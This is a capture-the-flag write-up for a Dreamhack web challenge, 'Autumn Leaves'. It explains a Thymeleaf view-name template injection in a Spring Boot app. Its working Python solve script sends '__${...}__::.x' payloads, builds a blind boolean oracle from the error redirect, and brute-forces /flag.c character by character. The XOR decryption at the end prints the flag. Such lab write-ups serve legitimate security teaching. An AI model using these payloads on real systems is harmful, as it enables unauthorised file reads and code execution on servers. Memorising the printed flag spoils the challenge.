## Autumn Leaves  

<img src="images/chall.png" width=600>

This challenge involves a small Spring Boot application, with only three main endpoints.  

```java
@Controller
public class MainController {

    @GetMapping("/")
    public String main(){
        return "index";
    }

    @GetMapping("/user")
    public String router(@RequestParam(required = false, defaultValue = "guest") String id){
        return "user/" + id;
    }

    @GetMapping("/error_page")
    public String pageError(@RequestParam("status") String status, Model model){
        model.addAttribute("status", status);
        return "error";
    }
}
```

The Dockerfile adds a `flag.c` to root, but it isn't included in the chall dist and isn't referenced anywhere in the source code, so we can assume that we are meant to leak its contents somehow.  

```dockerfile
WORKDIR /app

COPY ./deploy/autumn-leaves-1.0-SNAPSHOT.jar .

RUN apt-get update && \
    apt-get install -y gcc

COPY ./deploy/flag.c /flag.c
RUN chmod 444 /flag.c && \
    chown root:$USER /flag.c
```

Looking at `/user`, we can immediately spot a huge vulnerability.  

The `id` URL parameter is directly concatenated to the `user/` directory path, which is then used to access a pre-defined Thymeleaf template.  

Thymeleaf parses view names as fragment expressions before rendering, which means any `__${ }__` expressions we inject will be evaluated by the pre-processing engine, giving us SSTI.  

```java
@GetMapping("/user")
public String router(@RequestParam(required = false, defaultValue = "guest") String id){
    return "user/" + id;
}
```

However, even though we have unrestricted SSTI, we still face a huge issue.  

The server disables the default error page and routes errors to its custom `MyErrorController` handler, which only reflects the HTTP status, meaning we can't view the output of our SSTI.  

```java
@Controller
public class MyErrorController implements ErrorController {
    @RequestMapping("/error")
    public RedirectView handleError(HttpServletRequest request) {
        Object status = request.getAttribute(RequestDispatcher.ERROR_STATUS_CODE);

        if (status != null) {
            Integer statusCode = Integer.valueOf(status.toString());
            return new RedirectView("/error_page?status=" + statusCode);

        }
        return new RedirectView("/error_page?status=");
    }
    @Override
    public String getErrorPath() {
        return "error";
    }
}
```

`Specfile` declares `allow_outgoing = false`, meaning we can't simply send SSTI output to a webhook.  

Furthermore, the static directory of the webapp is constrained to the pre-built `.jar` file and doesn't exist as an actual directory inside the container, meaning we also can't redirect SSTI output to a publicly accessible file.  

```
[wargame]
title = Autumn Leaves
flag = **REDACTED**
tags = web

[vm]
os = linux
memory = 128
disk = 1024
ports = 8080/tcp
allow_outgoing = false
docker_compose = false
```

Instead, we can leverage the webapp's own error handling to give ourselves an oracle.  

Using the payload below, if the condition is truthy, the Thymeleaf pre-processor will correctly resolve `id` to the pre-defined `guest` template, otherwise, a non-existent template will be accessed and redirected to the error page.  

```
__${ <cond> ? 'guest' : 'nonexistent' }__::.x
```

With this oracle, we can then leak the contents of `/flag.c`.  

I was too lazy to implement a binary search and settled for a simple iterative charset bruteforce.  

```python
charset = ' \n,;()0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!"#$%&\'*+-./:<=>?@[\\]^_{|}~'

contents = ''

while True:
    for char in charset:
        print("Trying:", char, '|', contents)

        payload = "new java.util.Scanner(new java.io.File(\"/flag.c\")).useDelimiter('\\A').next().codePointAt(%s) == %s" % (len(contents), ord(char))

        if oracle(payload):
            contents += char
            break
    else:
        contents += '?'
```

I managed to leak this much of `/flag.c`, which is enough to deduce that `/flag.c` secretly does an XOR decryption of the encrypted flag bytes.  

```c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <time.h>

void generate_random_hex_string(char *output, size_t length) {
    for (size_t i = 0; i < length; ++i) {
        int random_value = rand() % 256;
        snprintf(output + 2 * i, 3, "%02X", random_value);
    }
}

int main() {
    unsigned char bytes[] = {0x0f, 0x25, 0x3e, 0x05, 0x53, 0x7f, 0x0f, 0x56, 0x34, 0x01, 0x5a, 0x0b, 0x63, 0x4c, 0x01, 0x54, 0x01, 0x5b, 0x0c, 0x56, 0x7c, 0x41, 0x01, 0x41, 0x00, 0x04, 0x17, 0x60, 0x04, 0x2e, 0x5d, 0x0a, 0x58, 0x2a, 0x5f, 0x55, 0x28, 0x55, 0x0b, 0x08, 0x6e, 0x2e, 0x7a, 0x41, 0x4e, 0x70, 0x79, 0x60, 0x3e, 0x51, 0x4d, 0x76, 0x72, 0x03, 0x24, 0x36, 0x57, 0x02, 0x7c, 0x2b, 0x76, 0x06, 0x0c, 0x60, 0x3c, 0x56, 0x40, 0x4c};
    int len = sizeof(bytes);

    srand(time(NULL));

    size_t length = 16;
    char hex_string[2 * length + 1];

    generate_random_hex_string(hex_string, length);
    hex_string[2 * length] = '\0';

    const char *str = "KmE51Fn4P999Uy1a2l43Ix3s84tX6H98hHm7Jcn9VHJtvIHXXgyFD1EWg7KICgjUZ5s1";

    for (int i = 0; i < len; i++) {
        bytes[i] ^= str[i];
    }
    
    printf("%s ", hex_string);
    printf("Flag is : ");
    for (int 
```

With this knowledge, we can simply reproduce the XOR decryption logic to recover the flag.  

Below are my full solve scripts for this challenge.  

```python
import requests

url = 'http://host3.dreamhack.games:18591/'
s = requests.Session()

def ssti(expr):
    payload = '__${ %s }__::.x' % expr

    res = s.get(f"{url}/user", params={
        "id": payload
    })  

    return res.text

def oracle(cond): 
    payload = "(%s) ? 'guest' : 'nonexistent'" % cond

    return 'oops' not in ssti(payload).lower()

# bruteforce flag.c
charset = ' \n,;()0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!"#$%&\'*+-./:<=>?@[\\]^_{|}~'

contents = ''

while True:
    for char in charset:
        print("Trying:", char, '|', contents)

        payload = "new java.util.Scanner(new java.io.File(\"/flag.c\")).useDelimiter('\\A').next().codePointAt(%s) == %s" % (len(contents), ord(char))

        if oracle(payload):
            contents += char
            break
    else:
        contents += '?'
```

```python
# xor decrypt flag

bytes_data = bytearray([
    0x0f, 0x25, 0x3e, 0x05, 0x53, 0x7f, 0x0f, 0x56,
    0x34, 0x01, 0x5a, 0x0b, 0x63, 0x4c, 0x01, 0x54,
    0x01, 0x5b, 0x0c, 0x56, 0x7c, 0x41, 0x01, 0x41,
    0x00, 0x04, 0x17, 0x60, 0x04, 0x2e, 0x5d, 0x0a,
    0x58, 0x2a, 0x5f, 0x55, 0x28, 0x55, 0x0b, 0x08,
    0x6e, 0x2e, 0x7a, 0x41, 0x4e, 0x70, 0x79, 0x60,
    0x3e, 0x51, 0x4d, 0x76, 0x72, 0x03, 0x24, 0x36,
    0x57, 0x02, 0x7c, 0x2b, 0x76, 0x06, 0x0c, 0x60,
    0x3c, 0x56, 0x40, 0x4c
])

key = b"KmE51Fn4P999Uy1a2l43Ix3s84tX6H98hHm7Jcn9VHJtvIHXXgyFD1EWg7KICgjUZ5s1"

flag = bytes(b ^ k for b, k in zip(bytes_data, key))

print("Flag:", flag.decode())
```

Flag: `DH{0b9abd8c26505378e592280c82fd20b2bb6e18f058918f64062aa057b5af5fc3}`